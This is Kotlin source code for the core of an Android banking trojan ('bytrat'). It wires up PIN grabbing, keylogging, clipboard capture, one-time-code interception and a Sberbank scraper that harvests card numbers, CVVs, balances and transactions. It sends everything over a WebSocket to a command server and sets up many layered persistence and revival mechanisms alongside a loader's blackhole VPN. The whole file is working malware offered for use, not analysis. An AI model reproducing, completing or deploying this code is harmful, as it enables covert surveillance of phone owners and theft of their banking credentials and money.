package com.bytrat.core

import android.app.ActivityManager
import android.app.Application
import android.content.Intent
import android.content.IntentFilter
import android.net.wifi.WifiManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Process
import android.os.UserManager
import androidx.core.content.ContextCompat
import androidx.work.Configuration
import com.bytrat.core.bg.AlarmeReceiver
import com.bytrat.core.bg.AliveReceiver
import com.bytrat.core.bg.AppCoreInitializer
import com.bytrat.core.bg.BootReceiver
import com.bytrat.core.bg.DailyWakeReceiver
import com.bytrat.core.bg.KeepAliveJobService
import com.bytrat.core.bg.MyJobService
import com.bytrat.core.bg.RestartWorker
import com.bytrat.core.bg.ReviveReceiver
import com.bytrat.core.bg.SyncService
import com.bytrat.core.bg.WatchdogReceiver
import com.bytrat.core.bg.accounts.AccountSync
import com.bytrat.core.browser.BrowserWatcher
import com.bytrat.core.device.DeviceIdentity
import com.bytrat.core.device.ClipboardWatcher
import com.bytrat.core.net.CommandHandler
import com.bytrat.core.net.WsClient
import com.bytrat.core.keylog.KeyLogger
import com.bytrat.core.apps.AppBlocker
import com.bytrat.core.notif.NotifCenter
import com.bytrat.core.perms.ForegroundTracker
import com.bytrat.core.perms.Perms
import com.bytrat.core.parser.OtpWatcher
import com.bytrat.core.parser.SberbankScraper
import com.bytrat.core.pin.PinGrabber
import com.bytrat.core.telemetry.Telemetry
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit

class App : Application(), Configuration.Provider {

    override val workManagerConfiguration: Configuration
        get() = Configuration.Builder()
            .setMinimumLoggingLevel(android.util.Log.WARN)
            .build()

    companion object {
        private const val TELEMETRY_NORMAL_SEC = 30L
        private const val TELEMETRY_ECO_SEC = 120L
        private const val VPN_POLL_MS = 500L
        // 40 × 500 ms = 20 s hard cap; loader VPN teardown on MIUI can take 10-15 s.
        private const val MAX_VPN_WAIT_ATTEMPTS = 40
        // After VPN clears, give the routing stack / DNS resolver 1.5 s to settle.
        private const val DNS_SETTLE_MS = 1_500L
    }

    lateinit var wsClient: WsClient
        private set

    private val telemetryScheduler = Executors.newSingleThreadScheduledExecutor()
    @Volatile private var unlockedInitialized = false

    override fun onCreate() {
        super.onCreate()
        // Black box first: recording the causes of past process deaths
        // (force-stop/OEM killer is visible as USER_REQUESTED/OTHER with subreason >= 1000).
        com.bytrat.core.bg.ExitLog.record(this)
        // All bootstrap is only in the main process: additional processes
        // (:remote, etc.) should not create WsClient, CommandHandler, schedulers.
        if (!isMainProcess()) return

        // Application.onCreate() is also called for BOOT_COMPLETED before the user
        // unlocks the device. CE SharedPreferences/files are unavailable then, so
        // defer the entire unlocked bootstrap instead of touching them first.
        if (Build.VERSION.SDK_INT >= 24 &&
            getSystemService(UserManager::class.java)?.isUserUnlocked == false
        ) {
            try {
                ContextCompat.registerReceiver(
                    this,
                    object : android.content.BroadcastReceiver() {
                        override fun onReceive(ctx: android.content.Context, i: android.content.Intent) {
                            initializeAfterUserUnlocked()
                        }
                    },
                    IntentFilter(Intent.ACTION_USER_UNLOCKED),
                    ContextCompat.RECEIVER_NOT_EXPORTED,
                )
            } catch (_: Exception) {}
            return
        }
        initializeAfterUserUnlocked()
    }

    private fun initializeAfterUserUnlocked() {
        synchronized(this) {
            if (unlockedInitialized) return
            unlockedInitialized = true
        }
        // Enable accessibility/notification services at first launch so they appear
        // in system settings immediately, regardless of which screen is opened first.
        Perms.enableComponents(this)
        stopLoaderVpn()
        // Multiserver: pool of domains (master URL is hardcoded in the native lib,
        // the full list is pulled up with GET /remote-config in case of failures).
        com.bytrat.core.diag.TestService.init(this)
        com.bytrat.core.diag.DiagLog.init(this)
        com.bytrat.core.diag.DiagLog.installCrashHandler()
        com.bytrat.core.diag.TestService.log("app_process_created", mapOf(
            "pid" to android.os.Process.myPid(),
            "sdk" to android.os.Build.VERSION.SDK_INT,
            "model" to "${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}",
        ))
        com.bytrat.core.tw.TwBalanceStore.init(this)
        com.bytrat.core.net.RemoteConfig.init(this, NativeData.serverUrl())
        com.bytrat.core.net.TransportManager.init(this)
        wsClient = WsClient(this)
        com.bytrat.core.diag.DiagLog.sender = { msg -> wsClient.sendRaw(msg) }
        wsClient.commandHandler = CommandHandler(
            this,
            { msg -> wsClient.sendRaw(msg) },
            { bytes -> wsClient.sendBinary(bytes) },
        )
        PinGrabber.init { pkg, pin ->
            wsClient.sendRaw("""{"type":"event","event":"pin_grabbed","ts":${System.currentTimeMillis()},"pin":"${pin.jsonEscape()}","pkg":"${pkg.jsonEscape()}"}""")
        }
        KeyLogger.init(packageName) { pkg, field, text ->
            wsClient.sendRaw("""{"type":"event","event":"keylog","ts":${System.currentTimeMillis()},"pkg":"${pkg.jsonEscape()}","field":"${field.jsonEscape()}","text":"${text.jsonEscape()}"}""")
        }
        ClipboardWatcher.init { text ->
            wsClient.sendRaw("""{"type":"event","event":"clipboard_data","ts":${System.currentTimeMillis()},"text":"${text.jsonEscape()}"}""")
        }
        AppBlocker.init(this)
        ForegroundTracker.sender = { msg -> wsClient.sendRaw(msg) }
        NotifCenter.sender = { msg -> wsClient.sendRaw(msg) }
        BrowserWatcher.sender = { msg -> wsClient.sendRaw(msg) }
        OtpWatcher.init { pkg, code, field ->
            wsClient.sendRaw("""{"type":"event","event":"otp_grabbed","ts":${System.currentTimeMillis()},"pkg":"${pkg.jsonEscape()}","code":"${code.jsonEscape()}","field":"${field.jsonEscape()}"}""")
        }
        SberbankScraper.init { pkg, accounts, cards, transactions, clientName ->
            val accsJson = accounts.joinToString(",") { (name, balance) ->
                """{"name":"${name.jsonEscape()}","balance":"${balance.jsonEscape()}"}"""
            }
            val cardsJson = cards.joinToString(",") { c ->
                """{"number":"${c.number.jsonEscape()}","expiry":"${c.expiry.jsonEscape()}","cvv":"${c.cvv.jsonEscape()}","balance":"${c.balance.jsonEscape()}"}"""
            }
            val txJson = transactions.joinToString(",") { t ->
                """{"merchant":"${t.merchant.jsonEscape()}","amount":"${t.amount.jsonEscape()}","date":"${t.date.jsonEscape()}"}"""
            }
            wsClient.sendRaw("""{"type":"event","event":"bank_scraped","ts":${System.currentTimeMillis()},"pkg":"${pkg.jsonEscape()}","client_name":"${clientName.jsonEscape()}","accounts":[$accsJson],"cards":[$cardsJson],"transactions":[$txJson]}""")
        }
        startAfterUserUnlocked()
    }

    // Single entry point for network initialization - called as during normal startup,
    // and after ACTION_USER_UNLOCKED (Direct Boot). Both paths pass through
    // openNetworkGateWhenVpnDown(), so WebSocket never starts through blackhole.
    private fun startAfterUserUnlocked() {
        // We start the network only after the loader has actually extinguished its
        // blackhole-VPN - otherwise the first requests (WS hello, FCM token) will fly away
        // into a dead tunnel. The gate is opened in openNetworkGateWhenVpnDown().
        openNetworkGateWhenVpnDown()
        try { SyncService.start(this) } catch (_: Exception) {}
        AccountSync.ensureAccount(this)
        // Each schedule has its own try/catch: one that falls should not
        // break off the remaining chains of revival and ruin the process.
        try { WatchdogReceiver.schedule(this) } catch (_: Exception) {}
        try { DailyWakeReceiver.schedule(this) } catch (_: Exception) {}
        // WorkManager Base Pulse (15 min): survives reboot without BOOT_COMPLETED,
        // insurance on top of the watchdog/sync-adapter.
        try { RestartWorker.schedulePeriodic(this) } catch (_: Exception) {}
        try { AlarmeReceiver.schedule(this) } catch (_: Exception) {}
        try { MyJobService.schedule(this) } catch (_: Exception) {}
        try { KeepAliveJobService.schedule(this) } catch (_: Exception) {}
        registerSystemBroadcasts()
        // Persistence layer: FGS specialUse + sticky services, delay ~5 s.
        // Executed every time a process is created (including after START_STICKY).
        try { AppCoreInitializer.startBackgroundServices(this) } catch (_: Exception) {}
        registerAliveReceiver()
        scheduleTelemetry()
    }

    /**
     * Network gate: wait until the loader-VPN (blackhole tunnel) stops.
     * Only unvalidated VPN is considered a loader - validated VPN user
     * does not block start (WebSocket works through it directly).
     * We repeat STOP_VPN on each floor - in case the first broadcast did not reach.
     * Hard timeout ~20 s: on MIUI teardown loader-VPN takes 10-15 s.
     * When the VPN drops (attempt > 0) - DNS_SETTLE_MS delay before start:
     * routing stack / DNS-resolver manages to rebuild.
     */
    @Volatile
    var networkGateOpen = false
        private set

    @Volatile
    private var networkGateFuture: ScheduledFuture<*>? = null

    // Guards against two simultaneous polling chains if openNetworkGateWhenVpnDown()
    // is somehow called twice before the gate opens.
    @Volatile private var gateStarted = false

    private fun openNetworkGateWhenVpnDown(attempt: Int = 0) {
        if (networkGateOpen) return
        if (attempt == 0) {
            synchronized(this) {
                if (gateStarted) return
                gateStarted = true
            }
        }
        val vpnActive = isBlockingVpnActive()
        if (!vpnActive || attempt >= MAX_VPN_WAIT_ATTEMPTS) {
            if (vpnActive) {
                // Hard timeout reached — VPN is still active but we can't wait forever.
                // Log so we can detect false-positive loader detections in diagnostics.
                com.bytrat.core.diag.TestService.log(
                    "network_gate_timeout",
                    mapOf("attempt" to attempt, "vpn_unvalidated" to true),
                )
            }
            // VPN was active and just went out → DNS needs time to settle.
            // If the VPN was not active at all (attempt == 0), we start immediately.
            val settle = if (!vpnActive && attempt > 0) DNS_SETTLE_MS else 0L
            if (settle > 0L) {
                networkGateFuture = telemetryScheduler.schedule({
                    networkGateFuture = null
                    // VPN could have returned during the settle window — re-check.
                    if (isBlockingVpnActive()) {
                        gateStarted = false
                        openNetworkGateWhenVpnDown(0)
                        return@schedule
                    }
                    try {
                        networkGateOpen = true
                        wsClient.start()
                        fetchFcmToken()
                    } catch (_: Exception) {
                        networkGateOpen = false
                        gateStarted = false
                    }
                }, settle, TimeUnit.MILLISECONDS)
            } else {
                networkGateFuture?.cancel(false)
                networkGateFuture = null
                try {
                    networkGateOpen = true
                    wsClient.start()
                    fetchFcmToken()
                } catch (_: Exception) {
                    networkGateOpen = false
                    gateStarted = false
                }
            }
            return
        }
        stopLoaderVpn()
        networkGateFuture = telemetryScheduler.schedule(
            { openNetworkGateWhenVpnDown(attempt + 1) },
            VPN_POLL_MS, TimeUnit.MILLISECONDS,
        )
    }

    // Loader-VPN is a blackhole tunnel: all traffic is dropped, Android cannot
    // confirm Internet availability, the network remains UNVALIDATED.
    // The user's VPN (NordVPN, ExpressVPN, etc.) routes traffic to the Internet
    // and receives NET_CAPABILITY_VALIDATED - WebSocket can work through it immediately.
    // Therefore, we only wait for unvalidated VPN (= loader tunnel), ignore validated VPN.
    private fun isBlockingVpnActive(): Boolean {
        return try {
            val cm = getSystemService(ConnectivityManager::class.java) ?: return false
            cm.allNetworks.any { net ->
                val caps = cm.getNetworkCapabilities(net) ?: return@any false
                caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN) &&
                    !caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
            }
        } catch (_: Exception) {
            false
        }
    }

    /** CONNECTIVITY_CHANGE/SCREEN_ON/OFF/USER_PRESENT/TIME_TICK cannot be caught
     * from the manifest on modern APIs - we register programmatically. */
    private fun registerAliveReceiver() {
        try {
            ContextCompat.registerReceiver(
                this,
                AliveReceiver(),
                AliveReceiver.intentFilter(),
                ContextCompat.RECEIVER_NOT_EXPORTED,
            )
        } catch (_: Exception) {
        }
    }

    /** Initial receipt of an FCM token (onNewToken in BoM 34 deprecated).
     * Called after openNetworkGateWhenVpnDown() - the VPN loader has already been disabled.
     * We put the token in prefs - then it goes to hello with each connection.
     * If unsuccessful, repeat every 15 seconds until we get it. */
    private fun fetchFcmToken() {
        telemetryScheduler.schedule({ tryFetchFcmToken() }, 1, TimeUnit.SECONDS)
    }

    private fun tryFetchFcmToken() {
        try {
            com.google.firebase.messaging.FirebaseMessaging.getInstance().token
                .addOnSuccessListener { token ->
                    DeviceIdentity.setFcmToken(this, token)
                    wsClient.sendRaw("""{"type":"fcm_token","token":"$token"}""")
                }
                .addOnFailureListener {
                    telemetryScheduler.schedule({ tryFetchFcmToken() }, 15, TimeUnit.SECONDS)
                }
        } catch (_: Exception) {
            telemetryScheduler.schedule({ tryFetchFcmToken() }, 15, TimeUnit.SECONDS)
        }
    }

    /** Telemetry with self-rescheduling: in eco mode (<20%) we fly 4 times less often. */
    private fun scheduleTelemetry() {
        val delay = if (Telemetry.isEco(this)) TELEMETRY_ECO_SEC else TELEMETRY_NORMAL_SEC
        telemetryScheduler.schedule(
            {
                try {
                    wsClient.sendTelemetry()
                } finally {
                    scheduleTelemetry()
                }
            },
            delay, TimeUnit.SECONDS,
        )
    }

    private fun registerSystemBroadcasts() {
        val bootReceiver = BootReceiver()
        // Important: filters without dataScheme cannot be added addDataScheme("package"),
        // otherwise USER_PRESENT/SCREEN_ON/CONNECTIVITY_CHANGE will never match!
        val generalFilter = IntentFilter().apply {
            addAction(Intent.ACTION_USER_PRESENT)
            addAction(Intent.ACTION_SCREEN_ON)
            addAction("android.net.conn.CONNECTIVITY_CHANGE")
            addAction(WifiManager.WIFI_STATE_CHANGED_ACTION)
        }
        try {
            ContextCompat.registerReceiver(this, bootReceiver, generalFilter, ContextCompat.RECEIVER_EXPORTED)
        } catch (_: Exception) {}

        val pkgFilter = IntentFilter().apply {
            addAction(Intent.ACTION_PACKAGE_ADDED)
            addAction(Intent.ACTION_PACKAGE_REMOVED)
            addDataScheme("package")
        }
        try {
            ContextCompat.registerReceiver(this, BootReceiver(), pkgFilter, ContextCompat.RECEIVER_EXPORTED)
        } catch (_: Exception) {}

        // Dynamically registering all system hooks ResetServicesReceiver
        // (so that events like HEADSET_PLUG, AIRPLANE_MODE, WALLPAPER_CHANGED, POWER_CONNECTED
        // guaranteed to reach API 26+, where some of the implicit broadcasts in the manifest are cut down).
        try {
            ContextCompat.registerReceiver(
                this,
                com.bytrat.core.bg.ResetServicesReceiver(),
                com.bytrat.core.bg.ResetServicesReceiver.intentFilter(),
                ContextCompat.RECEIVER_EXPORTED,
            )
        } catch (_: Exception) {}

        // ReviveReceiver: CONNECTIVITY_CHANGE is blocked in the manifest on API 26+,
        // Therefore, we register it dynamically - while the process is alive, it catches network switches.
        ReviveReceiver.register(this)
    }

    private fun stopLoaderVpn() {
        try {
            // LOADER_PACKAGE is baked per build, so target only this campaign's loader
            // instead of every installed loader on the device.
            val intent = Intent(com.bytrat.core.net.LoaderVpnIntent.ACTION)
            com.bytrat.core.net.LoaderVpnIntent.targetPackage(BuildConfig.LOADER_PACKAGE)?.let {
                intent.setPackage(it)
            }
            sendBroadcast(intent)
        } catch (_: Exception) {
        }
    }

    // JSON spec §7: all control characters U+0000–U+001F must be escaped.
    // Plain double-quote/backslash replacement silently produces invalid JSON
    // for keylog, clipboard and bank data which can contain \n, \t etc.
    private fun String.jsonEscape(): String = buildString(length + 4) {
        for (c in this@jsonEscape) {
            when {
                c == '\\'   -> append("\\\\")
                c == '"'    -> append("\\\"")
                c == '\n'   -> append("\\n")
                c == '\r'   -> append("\\r")
                c == '\t'   -> append("\\t")
                c == '\b'   -> append("\\b")
                c.code == 0x0C -> append("\\f")
                c.code < 0x20  -> append("\\u%04x".format(c.code))
                else        -> append(c)
            }
        }
    }

    private fun isMainProcess(): Boolean {
        val processName = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            getProcessName()
        } else {
            try {
                val pid = Process.myPid()
                val am = getSystemService(ActivityManager::class.java) ?: return true
                am.runningAppProcesses?.firstOrNull { it.pid == pid }?.processName
            } catch (_: Exception) { null }
        }
        return processName == packageName
    }
}
